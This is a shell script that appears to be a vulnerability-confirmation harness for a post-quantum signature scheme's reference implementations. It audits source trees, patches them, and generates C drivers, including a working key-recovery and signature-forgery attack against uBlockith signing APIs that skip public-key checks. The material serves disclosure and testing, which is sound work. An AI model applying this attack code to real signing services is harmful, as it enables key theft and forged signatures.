#!/usr/bin/env sh
# sign-05-15 standalone witness:
# Chinith's specified Sign(msg, sk, pk) and exported internal signing APIs
# (*_unpacked_sign_with_randomness, sm4th_sign, ublockith_sign, vistrutith_sign_opt_*)
# omit pk == OWF(sk) checks across all 28 Reference and Optimized trees.
#
# 0. Source audit across all 28 Reference & Optimized trees.
# 1. Unmodified controls on uBlockith-d3-256f and SM4th-EM-d2-128f-loose:
#    - Top-level NGCC sig_sign recomputes owf_output from sk (clean control).
#    - Unmodified binaries omit a0_tilde from chall_3 (sign-05-1), so
#      verify(wrong_pk, sig) accepts without leaking via chall_3.
#    - Unmodified SM4th-EM-d2 has a shipped d=2 q_star completeness bug:
#      honest prover/verifier satisfy a0_p ^ a0_v == u_star_1 * Delta^2 != 0.
# 2. Spec-faithful (a0_tilde-bound chall_3 ONLY) uBlockith-d3-256f:
#    full 256-bit master key recovery in 32 signing calls with fresh random rho
#    + verified fresh-message forgery.
# 3. Spec-faithful (a0_tilde-bound chall_3 ONLY) SM4th-d3-128f-loose:
#    8 final-round secret bytes (Rounds 29 & 28) recovered in 8 calls (2,048 hashes).
# 4. Spec-repaired (a0_tilde + d=2 q_star fix) SM4th-EM-d2-128f-loose:
#    full 128-bit master key recovery in 16 calls (4,096 hashes, zero brute force)
#    + verified fresh-message forgery.

set -eu

here=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
id=sign-05-15
cc=${CC:-gcc}
command -v "$cc" >/dev/null 2>&1 || { echo "SKIP $id: no C compiler"; exit 77; }
command -v python3 >/dev/null 2>&1 || { echo "SKIP $id: no python3"; exit 77; }

top="$here/Implementations"
ref="$top/Reference_Implementation"
opt="$top/Optimized_Implementation"

if [ ! -d "$ref" ] || [ ! -d "$opt" ]; then
    echo "NOT CONFIRMED $id: Implementations directory not found under $here"
    exit 1
fi

# ---------------------------------------------------------------------------
# Step 0: Source audit across all 28 Reference and Optimized trees
# ---------------------------------------------------------------------------
python3 -B - "$ref" "$opt" <<'PYEOF'
import pathlib, re, sys

ref = pathlib.Path(sys.argv[1])
opt = pathlib.Path(sys.argv[2])
trees = sorted([p for p in ref.iterdir() if p.is_dir()] + [p for p in opt.iterdir() if p.is_dir()])
assert len(trees) == 28, f"expected 28 trees, got {len(trees)}"

em_d2_qstar = 0
for t in trees:
    s = t.name
    alg = (t / f"{s}_AlgorithmInstance.c").read_text(encoding="utf-8", errors="replace")
    wrap = (t / f"{s}.c").read_text(encoding="utf-8", errors="replace")
    assert f"{s}_sign_with_randomness(" in alg, f"{t}: sig_sign missing wrapper"
    assert f"{s}_unpack_private_key(" in wrap and f"{s}_owf(" in wrap, f"{t}: unpack missing owf"
    m_unp = re.search(
        rf"int\s+{re.escape(s)}_unpacked_sign_with_randomness\s*\([^)]*\)\s*\{{(.*?)\n\}}",
        wrap, re.S,
    )
    assert m_unp, f"{t}: missing unpacked_sign_with_randomness"
    body = m_unp.group(1)
    assert f"{s}_owf(" not in body and "validate_keypair" not in body, f"{t}: unexpected pk check"
    assert re.search(r"(sm4th_sign|ublockith_sign|vistrutith_sign_opt_\w+)\s*\(", body), f"{t}: missing core sign call"

    sig_txt = (t / "sig_impl.c").read_text(encoding="utf-8", errors="replace")
    for extra in ("utils_ublock/sig_impl_ublock.c", "utils_vistrutah/sig_impl_vistrutith.c"):
        p = t / extra
        if p.is_file():
            sig_txt += p.read_text(encoding="utf-8", errors="replace")
    assert "num_a_tilde = deg - 1" in sig_txt, f"{t}: expected sign-05-1 a0_tilde omission"

    if s.startswith("sm4th_em_d2_"):
        sm4c = (t / "sm4th_sm4_128.c").read_text(encoding="utf-8", errors="replace")
        assert "bfSSS_add(bf_v_star_1, bf_u_star_0)" in sm4c, f"{t}: missing prover d=2 v_star_1 bug"
        assert "bfSSS_add(q_star_0, bfSSS_mul(q_star_1, bf_delta))" in sm4c, f"{t}: missing verifier d=2 q_star bug"
        em_d2_qstar += 1

assert em_d2_qstar == 8, f"expected 8 SM4th-EM-d2 trees, got {em_d2_qstar}"
print("source_audit: 28/28 trees confirmed (NGCC sig_sign recomputes pk; *_unpacked_sign_with_randomness & core sign omit pk==OWF(sk); 28/28 omit a0_tilde; 8/8 SM4th-EM-d2 have d=2 q_star bug)")
PYEOF

tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT INT TERM

# Helper: patch sign-05-1 (bind a0_tilde into hash_challenge_3_init and hash_challenge_3)
patch_a0_binding() {
    dir=$1
    kind=$2
    python3 -B - "$dir" "$kind" <<'PYEOF'
import pathlib, sys

d = pathlib.Path(sys.argv[1])
kind = sys.argv[2]

def must_replace(path: pathlib.Path, old: str, new: str) -> None:
    txt = path.read_text(encoding="utf-8")
    assert old in txt, f"pattern not found in {path}:\n{old}"
    path.write_text(txt.replace(old, new, 1), encoding="utf-8")

# 1. sig_impl_internal.h
hdr = d / "sig_impl_internal.h"
must_replace(
    hdr,
    "void hash_challenge_3_init(H2_context_t* h2_ctx, const uint8_t* chall_2,\n"
    "                           const uint8_t* a_tilde, unsigned int lambda,\n"
    "                           unsigned int deg);",
    "void hash_challenge_3_init(H2_context_t* h2_ctx, const uint8_t* chall_2,\n"
    "                           const uint8_t* a0_tilde, const uint8_t* a_tilde,\n"
    "                           unsigned int lambda, unsigned int deg);",
)
must_replace(
    hdr,
    "void hash_challenge_3(const params_t* params, uint8_t* chall_3,\n"
    "                      const uint8_t* chall_2, const uint8_t* a_tilde,\n"
    "                      const uint8_t* ctr, unsigned int lambda);",
    "void hash_challenge_3(const params_t* params, uint8_t* chall_3,\n"
    "                      const uint8_t* chall_2, const uint8_t* a0_tilde,\n"
    "                      const uint8_t* a_tilde, const uint8_t* ctr,\n"
    "                      unsigned int lambda);",
)

# 2. sig_impl.c
sigc = d / "sig_impl.c"
must_replace(
    sigc,
    "void hash_challenge_3_init(H2_context_t* h2_ctx, const uint8_t* chall_2,\n"
    "                           const uint8_t* a_tilde, unsigned int lambda,\n"
    "                           unsigned int deg) {\n"
    "  const unsigned int lambda_bytes = lambda / 8;\n"
    "  const unsigned int num_a_tilde = deg - 1;\n"
    "\n"
    "  H2_init(h2_ctx);\n"
    "  H2_update(h2_ctx, chall_2, 3 * lambda_bytes + 8);\n"
    "  H2_update(h2_ctx, a_tilde, lambda_bytes * num_a_tilde);\n"
    "}",
    "void hash_challenge_3_init(H2_context_t* h2_ctx, const uint8_t* chall_2,\n"
    "                           const uint8_t* a0_tilde, const uint8_t* a_tilde,\n"
    "                           unsigned int lambda, unsigned int deg) {\n"
    "  const unsigned int lambda_bytes = lambda / 8;\n"
    "  const unsigned int num_a_tilde = deg - 1;\n"
    "\n"
    "  H2_init(h2_ctx);\n"
    "  H2_update(h2_ctx, chall_2, 3 * lambda_bytes + 8);\n"
    "  H2_update(h2_ctx, a0_tilde, lambda_bytes);\n"
    "  H2_update(h2_ctx, a_tilde, lambda_bytes * num_a_tilde);\n"
    "}",
)
must_replace(
    sigc,
    "void hash_challenge_3(const params_t* params, uint8_t* chall_3,\n"
    "                      const uint8_t* chall_2, const uint8_t* a_tilde,\n"
    "                      const uint8_t* ctr, unsigned int lambda) {\n"
    "  H2_context_t h2_ctx;\n"
    "  hash_challenge_3_init(&h2_ctx, chall_2, a_tilde, lambda, params->deg);",
    "void hash_challenge_3(const params_t* params, uint8_t* chall_3,\n"
    "                      const uint8_t* chall_2, const uint8_t* a0_tilde,\n"
    "                      const uint8_t* a_tilde, const uint8_t* ctr,\n"
    "                      unsigned int lambda) {\n"
    "  H2_context_t h2_ctx;\n"
    "  hash_challenge_3_init(&h2_ctx, chall_2, a0_tilde, a_tilde, lambda, params->deg);",
)

if kind == "ublock":
    uc = d / "utils_ublock/sig_impl_ublock.c"
    must_replace(
        uc,
        "hash_challenge_3_init(&chall_3_ctx, chall_2, signature_a1_tilde(params, sig), lambda,\n"
        "                        params->deg);",
        "hash_challenge_3_init(&chall_3_ctx, chall_2, a0_tilde, signature_a1_tilde(params, sig), lambda,\n"
        "                        params->deg);",
    )
    must_replace(
        uc,
        "hash_challenge_3(params, chall_3, chall_2, dsignature_a1_tilde(params, sig),\n"
        "                   dsignature_ctr(params, sig), lambda);",
        "hash_challenge_3(params, chall_3, chall_2, a0_tilde, dsignature_a1_tilde(params, sig),\n"
        "                   dsignature_ctr(params, sig), lambda);",
    )
else:
    must_replace(
        sigc,
        "hash_challenge_3_init(&chall_3_ctx, chall_2, signature_a1_tilde(params, sig), lambda_f,\n"
        "                        params->deg);",
        "hash_challenge_3_init(&chall_3_ctx, chall_2, a0_tilde, signature_a1_tilde(params, sig), lambda_f,\n"
        "                        params->deg);",
    )
    must_replace(
        sigc,
        "hash_challenge_3(params, chall_3, chall_2, dsignature_a1_tilde(params, sig),\n"
        "                   dsignature_ctr(params, sig), lambda_f);",
        "hash_challenge_3(params, chall_3, chall_2, a0_tilde, dsignature_a1_tilde(params, sig),\n"
        "                   dsignature_ctr(params, sig), lambda_f);",
    )
PYEOF
}

# Helper: patch SM4th-EM-d2 d=2 q_star completeness bug
patch_em_d2_qstar() {
    dir=$1
    python3 -B - "$dir" <<'PYEOF'
import pathlib, sys

p = pathlib.Path(sys.argv[1]) / "sm4th_sm4_128.c"
txt = p.read_text(encoding="utf-8")
old1 = "  zk_hash_SSS_3_finalize(a0_tilde, a1_tilde, &hasher, bf_v_star_0,\n                         bfSSS_add(bf_v_star_1, bf_u_star_0));"
new1 = "  (void)bf_v_star_1;\n  zk_hash_SSS_3_finalize(a0_tilde, a1_tilde, &hasher, bf_v_star_0, bf_u_star_0);"
old2 = "  bfSSS_t q_star_1 = bfSSS_sum_poly(q_key + ell + SM4TH_LAMBDA);\n  bfSSS_t q_star   = bfSSS_add(q_star_0, bfSSS_mul(q_star_1, bf_delta));"
new2 = "  bfSSS_t q_star   = q_star_0;"
assert old1 in txt and old2 in txt, "SM4th-EM-d2 q_star lines not found"
p.write_text(txt.replace(old1, new1, 1).replace(old2, new2, 1), encoding="utf-8")
PYEOF
}

build_ublock() {
    src_dir=$1; drv_c=$2; out_bin=$3
    common="auxfunc.c bavc.c compat.c drng.c fields.c params.c prg.c random_oracle.c sig_impl.c universal_hashing.c utils.c vole.c"
    ublock="owf.c utils_ublock/sig_impl_ublock.c utils_ublock/ublock_affine.c utils_ublock/ublock_constraints.c utils_ublock/ublock_core.c utils_ublock/ublock_ecb.c utils_ublock/ublock_witness.c utils_ublock/ublockith_ublock_256.c utils_ballet/Ballet256256_coreE.c ublockith_d3_256f.c ublockith_d3_256f_AlgorithmInstance.c"
    files=""
    for f in $common $ublock; do files="$files $src_dir/$f"; done
    incs="-I$src_dir -I$src_dir/utils_ublock -I$src_dir/utils_ballet"
    # shellcheck disable=SC2086
    "$cc" -O2 -std=gnu11 -w $incs -DUSE_BALLET=1 -DHAVE_BALLET_CORE=1 -c -o "$out_bin.o" "$drv_c"
    # shellcheck disable=SC2086
    "$cc" -O3 -std=c11 -pedantic -w $incs -include "$src_dir/fallbacks.h" -DUSE_BALLET=1 -DHAVE_BALLET_CORE=1 -DNDEBUG -o "$out_bin" "$out_bin.o" $files -lm
}

build_sm4_d3() {
    src_dir=$1; drv_c=$2; out_bin=$3
    common="auxfunc.c bavc.c compat.c drng.c fields.c params.c prg.c random_oracle.c sig_impl.c universal_hashing.c utils.c vole.c"
    sm4="owf.c sm4_witness.c sm4th_sm4_128.c sig_timing.c utils_sm4/sm4_affine.c utils_sm4/sm4_core.c utils_sm4/sm4_ecb.c utils_sm4/sm4_sbox.c sm4th_d3_128f_loose.c sm4th_d3_128f_loose_AlgorithmInstance.c"
    files=""
    for f in $common $sm4; do files="$files $src_dir/$f"; done
    incs="-I$src_dir -I$src_dir/utils_sm4"
    # shellcheck disable=SC2086
    "$cc" -O2 -std=gnu11 -w $incs -DSM4_SBOX_TABLE -c -o "$out_bin.o" "$drv_c"
    # shellcheck disable=SC2086
    "$cc" -O3 -std=c11 -pedantic -w $incs -include "$src_dir/fallbacks.h" -DSM4_SBOX_TABLE -DNDEBUG -o "$out_bin" "$out_bin.o" $files -lm
}

build_sm4_em() {
    src_dir=$1; drv_c=$2; out_bin=$3
    common="auxfunc.c bavc.c compat.c drng.c fields.c params.c prg.c random_oracle.c sig_impl.c universal_hashing.c utils.c vole.c"
    sm4="owf.c sm4_witness.c sm4th_sm4_128.c utils_sm4/sm4_affine.c utils_sm4/sm4_core.c utils_sm4/sm4_ecb.c utils_sm4/sm4_sbox.c sm4th_em_d2_128f_loose.c sm4th_em_d2_128f_loose_AlgorithmInstance.c"
    files=""
    for f in $common $sm4; do files="$files $src_dir/$f"; done
    incs="-I$src_dir -I$src_dir/utils_sm4"
    # shellcheck disable=SC2086
    "$cc" -O2 -std=gnu11 -w $incs -DSM4_SBOX_TABLE -c -o "$out_bin.o" "$drv_c"
    # shellcheck disable=SC2086
    "$cc" -O3 -std=c11 -pedantic -w $incs -include "$src_dir/fallbacks.h" -DSM4_SBOX_TABLE -DNDEBUG -o "$out_bin" "$out_bin.o" $files -lm
}

# ---------------------------------------------------------------------------
# Prepare temporary source trees
# ---------------------------------------------------------------------------
cp -R "$ref/ublockith_d3_256f" "$tmp/ublock_patched"
patch_a0_binding "$tmp/ublock_patched" ublock

cp -R "$ref/sm4th_d3_128f_loose" "$tmp/sm4_d3_patched"
patch_a0_binding "$tmp/sm4_d3_patched" sm4

cp -R "$ref/sm4th_em_d2_128f_loose" "$tmp/sm4_em_patched"
patch_a0_binding "$tmp/sm4_em_patched" sm4
patch_em_d2_qstar "$tmp/sm4_em_patched"

# ---------------------------------------------------------------------------
# Driver 1a: Unmodified uBlockith-d3-256f control
# ---------------------------------------------------------------------------
cat > "$tmp/drv_ctrl_ublock.c" <<'CEOF'
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "drng.h"
#include "ublockith_d3_256f.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char*, unsigned long long*, unsigned char*, unsigned long long*);
extern int sig_sign(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long*);
extern int sig_verify(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long);

DRNG_ctx drng_algorithm;

int main(void) {
    unsigned char seed[48];
    for (int i = 0; i < 48; ++i) seed[i] = (unsigned char)(0x11 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, pklen), *pk_wrong = calloc(1, pklen);
    uint8_t *sk = calloc(1, sklen), *sig = calloc(1, snlen);
    unsigned char msg[] = "control-msg-ublock";

    if (sig_keygen(pk, &pklen, sk, &sklen) != 0) return 2;
    memcpy(pk_wrong, pk, pklen);
    pk_wrong[32] ^= 0x01u;

    /* Clean control: top-level NGCC sig_sign recomputes pk from sk */
    unsigned long long sl = snlen;
    int rc_s = sig_sign(sk, sklen, msg, sizeof(msg) - 1, sig, &sl);
    int rc_vt = sig_verify(pk, pklen, sig, sl, msg, sizeof(msg) - 1);
    int rc_vw = sig_verify(pk_wrong, pklen, sig, sl, msg, sizeof(msg) - 1);

    /* Unmodified internal API with wrong owf_output: accepted due to sign-05-1 */
    ublockith_d3_256f_unpacked_private_key_t usk;
    if (ublockith_d3_256f_unpack_private_key(&usk, sk) != 0) return 2;
    usk.owf_output[0] ^= 0x01u;
    uint8_t rho[32];
    get_random_number(&drng_algorithm, rho, 256);
    size_t sig_sz = snlen;
    int rc_us = ublockith_d3_256f_unpacked_sign_with_randomness(&usk, msg, sizeof(msg) - 1, rho, sizeof(rho), sig, &sig_sz);
    int rc_uv_wrong = ublockith_d3_256f_verify(pk_wrong, msg, sizeof(msg) - 1, sig, sig_sz);
    ublockith_d3_256f_clear_unpacked_private_key(&usk);

    printf("control_unmod_ublockith_d3_256f: ngcc_sig_sign=%d verify(true_pk)=%d verify(wrong_pk)=%d | unpacked(wrong_pk)=%d verify_unmod(wrong_pk)=%d\n",
           rc_s, rc_vt, rc_vw, rc_us, rc_uv_wrong);
    free(pk); free(pk_wrong); free(sk); free(sig);
    return (rc_s == 0 && rc_vt == 0 && rc_vw != 0 && rc_us == 0 && rc_uv_wrong == 0) ? 0 : 1;
}
CEOF

# ---------------------------------------------------------------------------
# Driver 1b: Unmodified SM4th-EM-d2-128f-loose control + d=2 q_star bug proof
# ---------------------------------------------------------------------------
cat > "$tmp/drv_ctrl_sm4_em.c" <<'CEOF'
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "drng.h"
#include "fields.h"
#include "params.h"
#include "sig_impl_internal.h"
#include "sm4th_em_d2_128f_loose.h"
#include "sm4th_sm4_128.h"
#include "vole.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char*, unsigned long long*, unsigned char*, unsigned long long*);
extern int sig_sign(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long*);
extern int sig_verify(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long);

DRNG_ctx drng_algorithm;

int main(void) {
    unsigned char seed[48];
    for (int i = 0; i < 48; ++i) seed[i] = (unsigned char)(0x22 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, pklen), *pk_wrong = calloc(1, pklen);
    uint8_t *sk = calloc(1, sklen), *sig = calloc(1, snlen);
    unsigned char msg[] = "control-msg-sm4em";

    if (sig_keygen(pk, &pklen, sk, &sklen) != 0) return 2;
    memcpy(pk_wrong, pk, pklen);
    pk_wrong[16] ^= 0x01u;

    unsigned long long sl = snlen;
    int rc_s = sig_sign(sk, sklen, msg, sizeof(msg) - 1, sig, &sl);
    int rc_vt = sig_verify(pk, pklen, sig, sl, msg, sizeof(msg) - 1);

    sm4th_em_d2_128f_loose_unpacked_private_key_t usk;
    if (sm4th_em_d2_128f_loose_unpack_private_key(&usk, sk) != 0) return 2;
    uint8_t true_out[16];
    memcpy(true_out, usk.owf_output, 16);
    usk.owf_output[0] ^= 0x01u;
    uint8_t rho[16];
    get_random_number(&drng_algorithm, rho, 128);
    size_t sig_sz = snlen;
    int rc_us = sm4th_em_d2_128f_loose_unpacked_sign_with_randomness(&usk, msg, sizeof(msg) - 1, rho, sizeof(rho), sig, &sig_sz);
    int rc_uv_wrong = sm4th_em_d2_128f_loose_verify(pk_wrong, msg, sizeof(msg) - 1, sig, sig_sz);

    /* Confirm shipped d=2 q_star completeness bug on an honest witness:
     * a0_p ^ a0_v == u_star_1 * Delta^2 != 0 */
    const params_t* params = sm4th_params_em_128f();
    const unsigned int ell = params->ell;
    const unsigned int ell_bytes = params->ell_bytes;
    const unsigned int ell_hat = params->ell_hat_bits;
    const unsigned int ell_hat_bytes = params->ell_hat_bytes;
    const unsigned int lf = params->lambda_f;
    const unsigned int lf_bytes = params->lambda_f_bytes;

    uint8_t rootkey[16], iv[IV_SIZE], chall_2[3 * 16 + 8], chall_3[16];
    get_random_number(&drng_algorithm, rootkey, 128);
    get_random_number(&drng_algorithm, iv, IV_SIZE * 8);
    get_random_number(&drng_algorithm, chall_2, sizeof(chall_2) * 8);

    uint8_t *u = malloc(ell_hat_bytes);
    uint8_t **V = malloc(lf * sizeof(uint8_t*));
    V[0] = calloc(lf, ell_hat_bytes);
    uint8_t **Q = malloc(lf * sizeof(uint8_t*));
    Q[0] = calloc(lf, ell_hat_bytes);
    for (unsigned int i = 1; i < lf; ++i) {
        V[i] = V[0] + i * ell_hat_bytes;
        Q[i] = Q[0] + i * ell_hat_bytes;
    }
    uint8_t hcom[32], hcom_v[32];
    uint8_t *c = malloc(ell_hat_bytes * (params->tau - 1));
    uint8_t *decom_i = malloc(params->lambda_bytes * (params->t_open + 2 * params->tau));
    uint16_t *dec = malloc(sizeof(uint16_t) * params->tau);
    bavc_t bavc;
    vole_commit(params, rootkey, iv, ell_hat, &bavc, c, u, V);

    for (;;) {
        get_random_number(&drng_algorithm, chall_3, 128);
        chall_3[15] = 0; /* clear w_grind = 8 trailing bits */
        if (decode_all_chall_3(params, dec, chall_3) && bavc_open(params, decom_i, &bavc, dec))
            break;
    }
    if (!vole_reconstruct(params, hcom_v, Q, iv, chall_3, decom_i, c, ell_hat)) return 2;

    uint8_t *d = malloc(ell_bytes);
    for (unsigned int i = 0; i < ell_bytes; ++i) d[i] = (uint8_t)(usk.witness[i] ^ u[i]);

    uint8_t a0_p[16], a1_tilde[16], a0_v[16];
    sm4_128_prover(params, a0_p, a1_tilde, usk.witness, u + ell_bytes, V, usk.owf_input, true_out, chall_2);
    sm4_128_verifier(params, a0_v, d, Q, usk.owf_input, true_out, chall_2, chall_3, a1_tilde);

    bf128_t bf_a0p = bf128_load(a0_p);
    bf128_t bf_a0v = bf128_load(a0_v);
    bf128_t diff = bf128_add(bf_a0p, bf_a0v);
    bf128_t bf_delta = bf128_load(chall_3);
    bf128_t u_star_1 = bf128_sum_poly_bits(u + ell_bytes + lf_bytes);
    bf128_t expected = bf128_mul(u_star_1, bf128_mul(bf_delta, bf_delta));
    uint8_t diff_b[16], exp_b[16], zero_b[16] = {0};
    bf128_store(diff_b, diff);
    bf128_store(exp_b, expected);

    int nonzero = (memcmp(diff_b, zero_b, 16) != 0);
    int exact_match = (memcmp(diff_b, exp_b, 16) == 0);

    printf("control_unmod_sm4th_em_d2_128f_loose: ngcc_sig_sign=%d verify(true_pk)=%d | unpacked(wrong_pk)=%d verify_unmod(wrong_pk)=%d | honest_d2_bug=(a0_p!=a0_v:%d, diff==u_star_1*Delta^2:%d)\n",
           rc_s, rc_vt, rc_us, rc_uv_wrong, nonzero, exact_match);

    bavc_clear(&bavc);
    sm4th_em_d2_128f_loose_clear_unpacked_private_key(&usk);
    free(d); free(dec); free(decom_i); free(c);
    free(V[0]); free(V); free(Q[0]); free(Q); free(u);
    free(pk); free(pk_wrong); free(sk); free(sig);
    return (rc_s == 0 && rc_vt == 0 && rc_us == 0 && rc_uv_wrong == 0 && nonzero && exact_match) ? 0 : 1;
}
CEOF

# ---------------------------------------------------------------------------
# Driver 2: Spec-faithful (a0_tilde-bound ONLY) uBlockith-d3-256f 32-call full key recovery
# ---------------------------------------------------------------------------
cat > "$tmp/drv_attack_ublock.c" <<'CEOF'
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include "drng.h"
#include "fields.h"
#include "params.h"
#include "random_oracle.h"
#include "sig_impl.h"
#include "sig_impl_internal.h"
#include "ublockith_d3_256f.h"
#include "universal_hashing.h"
#include "utils.h"
#include "utils_ublock/ublock.h"
#include "utils_ublock/ublockith_ublock_256.h"
#include "vole.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char*, unsigned long long*, unsigned char*, unsigned long long*);
extern int sig_sign(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long*);
extern int sig_verify(unsigned char*, unsigned long long, unsigned char*, unsigned long long, unsigned char*, unsigned long long);

DRNG_ctx drng_algorithm;

/* Forward uBlock linear layer M on 32 bytes (inverse of Steps 30-37 in ublock_constraints.c) */
static void rotl32_bytes_16(uint8_t out[16], const uint8_t in[16], unsigned int r) {
    for (unsigned int w = 0; w < 4; ++w) {
        uint32_t x = ((uint32_t)in[4 * w] << 24) | ((uint32_t)in[4 * w + 1] << 16) |
                     ((uint32_t)in[4 * w + 2] << 8) | (uint32_t)in[4 * w + 3];
        uint32_t y = rotl32_u(x, (uint8_t)r);
        out[4 * w]     = (uint8_t)(y >> 24);
        out[4 * w + 1] = (uint8_t)(y >> 16);
        out[4 * w + 2] = (uint8_t)(y >> 8);
        out[4 * w + 3] = (uint8_t)y;
    }
}

static void ublock_forward_M(uint8_t out[32], const uint8_t in[32]) {
    static const uint8_t pL[16] = {2, 7, 8, 13, 3, 6, 9, 12, 1, 4, 15, 10, 14, 11, 5, 0};
    static const uint8_t pR[16] = {6, 11, 1, 12, 9, 4, 2, 15, 7, 0, 13, 10, 14, 3, 8, 5};
    uint8_t x0[16], x1[16], t[16];
    memcpy(x0, in, 16);
    memcpy(x1, in + 16, 16);

    for (int i = 0; i < 16; ++i) x1[i] ^= x0[i];
    rotl32_bytes_16(t, x1, 4);  for (int i = 0; i < 16; ++i) x0[i] ^= t[i];
    rotl32_bytes_16(t, x0, 8);  for (int i = 0; i < 16; ++i) x1[i] ^= t[i];
    rotl32_bytes_16(t, x1, 8);  for (int i = 0; i < 16; ++i) x0[i] ^= t[i];
    rotl32_bytes_16(t, x0, 20); for (int i = 0; i < 16; ++i) x1[i] ^= t[i];
    for (int i = 0; i < 16; ++i) x0[i] ^= x1[i];
    for (int i = 0; i < 16; ++i) out[i]      = x0[pL[i]];
    for (int i = 0; i < 16; ++i) out[16 + i] = x1[pR[i]];
}

static inline uint8_t gf24_mul2(uint8_t b) {
    return (b & 0x08u) ? (uint8_t)(((b << 1) ^ 0x3u) & 0x0fu) : (uint8_t)((b << 1) & 0x0fu);
}

static void ublock_invert_key_schedule(uint8_t master_key[32], const uint8_t rk24[32]) {
    uint8_t K0[8], K1[8], K2[8], K3[8];
    memcpy(K0, rk24 + 0, 8);
    memcpy(K1, rk24 + 8, 8);
    memcpy(K2, rk24 + 16, 8);
    memcpy(K3, rk24 + 24, 8);

    for (int r = UBLOCK_ROUNDS; r >= 1; --r) {
        uint8_t t0[8], t1[8], prev_K2[8], prev_K3[8], tmp[8];
        memcpy(t0, K3, 8);
        memcpy(t1, K2, 8);

        /* prev_K2 = K0 ^ Sn(t0 ^ RC_{r-1}) */
        memcpy(tmp, t0, 8);
        uint32_t rc = UBLOCK_RC[r - 1];
        tmp[0] ^= (uint8_t)(rc >> 24);
        tmp[1] ^= (uint8_t)(rc >> 16);
        tmp[2] ^= (uint8_t)(rc >> 8);
        tmp[3] ^= (uint8_t)rc;
        ublock_apply_sn(tmp, 8);
        for (int i = 0; i < 8; ++i) prev_K2[i] = (uint8_t)(K0[i] ^ tmp[i]);

        /* prev_K3 = K1 ^ Tk(t1) */
        for (int i = 0; i < 8; ++i) {
            uint8_t hi = (uint8_t)((t1[i] >> 4) & 0x0fu);
            uint8_t lo = (uint8_t)(t1[i] & 0x0fu);
            uint8_t tkb = (uint8_t)((gf24_mul2(hi) << 4) | gf24_mul2(lo));
            prev_K3[i] = (uint8_t)(K1[i] ^ tkb);
        }

        /* (prev_K0 || prev_K1) = pk^{-1}(t0 || t1) */
        uint8_t t01[16], out_nib[32], in_nib[32], k01[16];
        memcpy(t01, t0, 8);
        memcpy(t01 + 8, t1, 8);
        for (int i = 0; i < 16; ++i) {
            out_nib[2 * i]     = (uint8_t)((t01[i] >> 4) & 0x0fu);
            out_nib[2 * i + 1] = (uint8_t)(t01[i] & 0x0fu);
        }
        for (int j = 0; j < 32; ++j) in_nib[pk[j]] = out_nib[j];
        for (int i = 0; i < 16; ++i) k01[i] = (uint8_t)((in_nib[2 * i] << 4) | in_nib[2 * i + 1]);

        memcpy(K0, k01, 8);
        memcpy(K1, k01 + 8, 8);
        memcpy(K2, prev_K2, 8);
        memcpy(K3, prev_K3, 8);
    }

    memcpy(master_key + 0,  K0, 8);
    memcpy(master_key + 8,  K1, 8);
    memcpy(master_key + 16, K2, 8);
    memcpy(master_key + 24, K3, 8);
}

/* Public-only verifier transcript extraction: uses ONLY (pk_in, pk_out_wrong, msg, sig) */
static int public_reconstruct_ublock(const params_t* params, const uint8_t* msg, size_t msglen,
                                     const uint8_t* sig, const uint8_t* pk_in, const uint8_t* pk_out,
                                     uint8_t chall_2_out[3 * 32 + 8], uint8_t a0_v_out[32]) {
    const unsigned int ell = params->ell;
    const unsigned int lambda = params->lambda;
    const unsigned int ell_hat = params->ell_hat_bits;
    const unsigned int ell_hat_bytes = params->ell_hat_bytes;
    const unsigned int utilde_bytes = params->utilde_bytes;

    uint8_t mu[64], iv[IV_SIZE], hcom[64], chall_1[5 * 32 + 8];
    hash_mu(params, mu, pk_in, UBLOCK_BLOCK, pk_out, UBLOCK_BLOCK, msg, msglen, lambda);
    hash_iv(iv, dsignature_iv_pre(params, sig), lambda);

    uint8_t** q = malloc(lambda * sizeof(uint8_t*));
    q[0] = calloc(lambda, ell_hat_bytes);
    for (unsigned int i = 1; i < lambda; ++i) q[i] = q[0] + i * ell_hat_bytes;

    if (!vole_reconstruct(params, hcom, q, iv, dsignature_chall_3(params, sig),
                          dsignature_decom_i(params, sig), dsignature_c(params, sig, 0), ell_hat)) {
        free_pointer_array(&q);
        return -1;
    }

    hash_challenge_1(params, chall_1, mu, hcom, dsignature_c(params, sig, 0), iv, lambda, ell, params->tau);

    H2_context_t chall_2_ctx;
    hash_challenge_2_init(&chall_2_ctx, chall_1, dsignature_u_tilde(params, sig), lambda);
    vole_hash_precomp_t vh_precomp;
    const int has_vh = vole_hash_precompute_init(&vh_precomp, chall_1, ell, lambda);
    const uint8_t* chall_3 = dsignature_chall_3(params, sig);
    const uint8_t* u_tilde = dsignature_u_tilde(params, sig);
    uint8_t Q_tilde[32 + UNIVERSAL_HASH_B];
    for (unsigned int i = 0; i < lambda; ++i) {
        if (has_vh) vole_hash_precomp(Q_tilde, &vh_precomp, q[i]);
